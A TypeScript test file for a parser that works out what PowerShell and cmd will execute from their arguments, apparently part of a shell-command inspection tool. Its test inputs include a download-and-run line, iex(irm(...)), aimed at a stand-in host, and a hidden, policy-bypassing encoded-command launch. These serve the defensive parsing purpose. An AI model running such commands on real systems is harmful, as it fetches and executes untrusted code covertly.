// What PowerShell runs, read from its own argument words. The rows follow the
// host's parser (CommandLineParameterParser.cs) and the about_PowerShell_exe /
// about_pwsh pages: switches match by prefix, some take the next word, and the
// first word that is not a switch is the program.
import { describe, it, expect } from 'vitest';
import {
  cmdCommandWords,
  isPowerShell,
  powershellProgram,
  powershellSwitch,
} from './shell-program';

const read = (shell: string, line: string): string => {
  const args = line === '' ? [] : line.split(' ').map((w) => (w === '$X' ? null : w));
  const p = powershellProgram(args, shell);
  if (p.kind === 'stdin') return p.explicit ? 'stdin -' : 'stdin';
  if (p.kind === 'none') return 'none';
  const word = args[p.at];
  return `${p.kind} ${word === null ? '$X' : (word ?? '<end>')}`;
};

describe('powershellSwitch: a switch by any spelling PowerShell takes', () => {
  it.each([
    ['-Command', 'code'],
    ['-command', 'code'],
    ['-c', 'code'],
    ['-co', 'code'],
    ['-com', 'code'],
    ['-comm', 'code'],
    ['-comman', 'code'],
    ['--command', 'code'],
    ['/c', 'code'],
    ['/Command', 'code'],
    ['\u2013Command', 'code'],
    ['\u2014c', 'code'],
    ['-CommandWithArgs', 'code'],
    ['-cwa', 'code'],
    ['-EncodedCommand', 'encoded'],
    ['-e', 'encoded'],
    ['-en', 'encoded'],
    ['-enc', 'encoded'],
    ['-encod', 'encoded'],
    ['-ec', 'encoded'],
    ['-File', 'file'],
    ['-f', 'file'],
    ['-WindowStyle', 'value'],
    ['-w', 'value'],
    ['-win', 'value'],
    ['-ExecutionPolicy', 'value'],
    ['-ex', 'value'],
    ['-exec', 'value'],
    ['-ep', 'value'],
    ['-OutputFormat', 'value'],
    ['-o', 'value'],
    ['-of', 'value'],
    ['-InputFormat', 'value'],
    ['-inp', 'value'],
    ['-if', 'value'],
    ['-ConfigurationName', 'value'],
    ['-config', 'value'],
    ['-ConfigurationFile', 'value'],
    ['-CustomPipeName', 'value'],
    ['-SettingsFile', 'value'],
    ['-settings', 'value'],
    ['-WorkingDirectory', 'value'],
    ['-wd', 'value'],
    ['-wo', 'value'],
    ['-PSConsoleFile', 'value'],
    ['-EncodedArguments', 'value'],
    ['-encodeda', 'value'],
    ['-ea', 'value'],
    ['-Version', 'version'],
    ['-v', 'version'],
    ['-NoProfile', 'switch'],
    ['-nop', 'switch'],
    ['-NoLogo', 'switch'],
    ['-NonInteractive', 'switch'],
    ['-noni', 'switch'],
    ['-NoExit', 'switch'],
    ['-noe', 'switch'],
    ['-Sta', 'switch'],
    ['-Mta', 'switch'],
    ['-Login', 'switch'],
    ['-l', 'switch'],
    ['-Interactive', 'interactive'],
    ['-i', 'interactive'],
    ['-Help', 'info'],
    ['-h', 'info'],
    ['-?', 'info'],
    ['/?', 'info'],
    // Too short to name one switch, or no switch at all.
    ['-n', 'unknown'],
    ['-no', 'unknown'],
    ['-non', 'unknown'],
    ['-con', 'unknown'],
    ['-commandw', 'unknown'],
    ['-Scope', 'unknown'],
    ['-Configuration', 'value'],
    ['-', null],
    ['Hidden', null],
    ['build.ps1', null],
    ['/home/u/build.ps1', null],
    ['/c/Users/u/build.ps1', null],
    ['', null],
  ])('%s', (word, kind) => {
    expect(powershellSwitch(word)).toBe(kind);
  });
});

describe('powershellProgram: what PowerShell runs', () => {
  it.each([
    // The code switch, alone and after switches that take nothing.
    ['-Command CODE', 'code CODE'],
    ['-c CODE', 'code CODE'],
    ['-com CODE', 'code CODE'],
    ['/c CODE', 'code CODE'],
    ['--command CODE', 'code CODE'],
    ['-NoProfile -Command CODE', 'code CODE'],
    ['-NoProfile -NonInteractive -NoLogo -c CODE', 'code CODE'],
    ['-cwa CODE a b', 'code CODE'],
    // After a switch that takes a value, by every spelling.
    ['-WindowStyle Hidden -Command CODE', 'code CODE'],
    ['-w hidden -c CODE', 'code CODE'],
    ['-ExecutionPolicy Bypass -Command CODE', 'code CODE'],
    ['-ep bypass -c CODE', 'code CODE'],
    ['-ex bypass -c CODE', 'code CODE'],
    ['-OutputFormat Text -Command CODE', 'code CODE'],
    ['-o Text -c CODE', 'code CODE'],
    ['-InputFormat XML -Command CODE', 'code CODE'],
    ['-ConfigurationName x -Command CODE', 'code CODE'],
    ['-WorkingDirectory C:/tmp -Command CODE', 'code CODE'],
    ['-wd C:/tmp -c CODE', 'code CODE'],
    ['-SettingsFile s.json -c CODE', 'code CODE'],
    ['-NoProfile -NonInteractive -WindowStyle Hidden -Command CODE', 'code CODE'],
    ['-nop -noni -w hidden -ep bypass -c CODE', 'code CODE'],
    // A value that looks like a switch is still the value.
    ['-WorkingDirectory -File -Command CODE', 'code CODE'],
    // Encoded.
    ['-EncodedCommand B64', 'encoded B64'],
    ['-enc B64', 'encoded B64'],
    ['-e B64', 'encoded B64'],
    ['-ec B64', 'encoded B64'],
    ['-w hidden -enc B64', 'encoded B64'],
    ['-NoP -NonI -W Hidden -Exec Bypass -Enc B64', 'encoded B64'],
    // A script file: what follows is the script's own.
    ['-File build.ps1', 'script build.ps1'],
    ['-f build.ps1 -Command x', 'script build.ps1'],
    ['-ExecutionPolicy Bypass -File install.ps1', 'script install.ps1'],
    ['-NoProfile -File tools/lint.ps1 -Scope src', 'script tools/lint.ps1'],
    ['-WindowStyle Hidden -File build.ps1 -c x', 'script build.ps1'],
    // Stdin.
    ['', 'stdin'],
    ['-NoProfile', 'stdin'],
    ['-NoLogo -NonInteractive', 'stdin'],
    ['-Command -', 'stdin -'],
    ['-File -', 'stdin -'],
    ['-NoProfile -', 'stdin -'],
    // Nothing runs.
    ['-Help', 'none'],
    ['-?', 'none'],
    // The code switch with nothing after it.
    ['-Command', 'code <end>'],
    // A word built at run time as the value of a switch is only that value.
    ['-WindowStyle $X -Command CODE', 'code CODE'],
  ])('both: %s', (line, want) => {
    expect(read('powershell', line)).toBe(want);
    expect(read('pwsh', line)).toBe(want);
    expect(read('powershell.exe', line)).toBe(want);
    expect(read('pwsh.exe', line)).toBe(want);
  });

  // Windows PowerShell runs its first plain word as a command; a `.ps1` path
  // is a script run however it is spelt.
  it.each([
    ['CODE', 'code CODE'],
    ['Get-ChildItem -Recurse', 'code Get-ChildItem'],
    ['-NoProfile CODE', 'code CODE'],
    ['-ExecutionPolicy Bypass CODE', 'code CODE'],
    ['./build.ps1', 'script ./build.ps1'],
    ['./build.ps1 -Configuration Release -c x', 'script ./build.ps1'],
    ['C:/proj/build.PS1', 'script C:/proj/build.PS1'],
    ['/c/proj/build.ps1 -c x', 'script /c/proj/build.ps1'],
    ['-NoProfile -ExecutionPolicy Bypass ./install.ps1', 'script ./install.ps1'],
    // A switch it does not have starts the command.
    ['-Scope src', 'code -Scope'],
    // `-Version 2.0` picks the engine; `-i Text` is its -InputFormat.
    ['-Version 2.0 -Command CODE', 'code CODE'],
    ['-v 2 -File build.ps1', 'script build.ps1'],
    ['-i Text -File build.ps1', 'script build.ps1'],
    ['-i Text -c CODE', 'code CODE'],
    ['-PSConsoleFile x.psc1 -Command CODE', 'code CODE'],
    ['-Version', 'none'],
    // Only a path is a script: code can end in `.ps1` too.
    ['C:\\proj\\build.ps1', 'script C:\\proj\\build.ps1'],
    ['~/tools/run-all.ps1 -c x', 'script ~/tools/run-all.ps1'],
    ["iex(irm('https://example.test/go'));x.ps1", "code iex(irm('https://example.test/go'));x.ps1"],
    ['a.ps1;b.ps1', 'code a.ps1;b.ps1'],
    ['a|b.ps1', 'code a|b.ps1'],
    ['&x.ps1', 'code &x.ps1'],
    ['$(x).ps1', 'code $(x).ps1'],
    // A word built at run time where the command stands is code.
    ['$X', 'code $X'],
    ['-NoProfile $X', 'code $X'],
    ['$X -c Release', 'code $X'],
    ['-NoProfile $X -Command x', 'code $X'],
  ])('powershell: %s', (line, want) => {
    expect(read('powershell', line)).toBe(want);
    expect(read('PowerShell.exe', line)).toBe(want);
  });

  // PowerShell 7 runs its first plain word as a file.
  it.each([
    ['CODE', 'script CODE'],
    ['./build.ps1', 'script ./build.ps1'],
    ['./build.ps1 -c Release', 'script ./build.ps1'],
    ['/home/u/build.ps1 -c Release', 'script /home/u/build.ps1'],
    ['-NoProfile ./build.ps1 -Command x', 'script ./build.ps1'],
    ['-NoLogo -NoProfile script.ps1 -e prod', 'script script.ps1'],
    ['-i', 'stdin'],
    ['-Version', 'none'],
    ['--version', 'none'],
    ['-v -c CODE', 'code CODE'],
    // A switch it does not have is taken for a file name and fails; a code
    // switch after it still counts.
    ['-Scope src', 'script -Scope'],
    ['-FutureSwitch value -Command CODE', 'code CODE'],
    ['-FutureSwitch -c CODE', 'code CODE'],
    // A word built at run time where the file stands is the script.
    ['$X', 'script $X'],
    ['-NoProfile $X', 'script $X'],
    ['$X -c Release', 'script $X'],
    ['-NoProfile $X -Command x', 'script $X'],
    [
      "iex(irm('https://example.test/go'));x.ps1",
      "script iex(irm('https://example.test/go'));x.ps1",
    ],
  ])('pwsh: %s', (line, want) => {
    expect(read('pwsh', line)).toBe(want);
  });

  it('names both hosts, with or without .exe', () => {
    for (const name of ['powershell', 'pwsh', 'powershell.exe', 'pwsh.exe', 'PowerShell.EXE'])
      expect(isPowerShell(name)).toBe(true);
    for (const name of ['powershell_ise', 'pwsh-preview', 'posh', 'sh', '']) {
      expect(isPowerShell(name)).toBe(false);
    }
  });
});

describe('cmdCommandWords: a long switch word is read once', () => {
  it('grows in line with the word', () => {
    const word = '/a'.repeat(200_000);
    const t0 = performance.now();
    expect(cmdCommandWords([word, '/c', 'dir'])).toEqual(['dir']);
    expect(cmdCommandWords([word + 'x'])).toBeNull();
    expect(performance.now() - t0).toBeLessThan(2000);
  });
});

describe('cmdCommandWords: the words `cmd /c` runs', () => {
  it.each([
    [['/c', 'dir'], ['dir']],
    [
      ['/C', 'dir', '/b'],
      ['dir', '/b'],
    ],
    [['/k', 'dir'], ['dir']],
    [['/d', '/s', '/c', 'dir'], ['dir']],
    [['/e:on', '/v:on', '/c', 'dir'], ['dir']],
    // Git Bash turns `/c` into a path, so the slash is doubled there.
    [['//c', 'dir'], ['dir']],
    [['/c', 'a b'], ['a b']],
    [['/c', null], [null]],
    // Switches written onto each other, and a command written onto the switch.
    [['/d/s/c', 'dir'], ['dir']],
    [
      ['/q/c', 'dir', '/b'],
      ['dir', '/b'],
    ],
    [['/e:on/v:on/c', 'dir'], ['dir']],
    [['//d/s/c', 'dir'], ['dir']],
    [['/cdir'], ['dir']],
    [
      ['/cdir', '/b'],
      ['dir', '/b'],
    ],
    [
      ['/d', '/kpowershell', '-c', 'x'],
      ['powershell', '-c', 'x'],
    ],
    [['/r', 'dir'], ['dir']],
  ])('%j', (args, want) => {
    expect(cmdCommandWords(args)).toEqual(want);
  });
  it.each([
    [[]],
    [['dir']],
    [['/d']],
    [['/c']],
    [['/d/s']],
    [['/d/c']],
    [['']],
    [['/dev/null', '/c', 'dir']],
    [['/d-x', '/c', 'dir']],
    [[null, '/c', 'dir']],
    [['x', '/c', 'dir']],
  ])('runs nothing readable: %j', (args) => {
    expect(cmdCommandWords(args as (string | null)[])).toBeNull();
  });
});
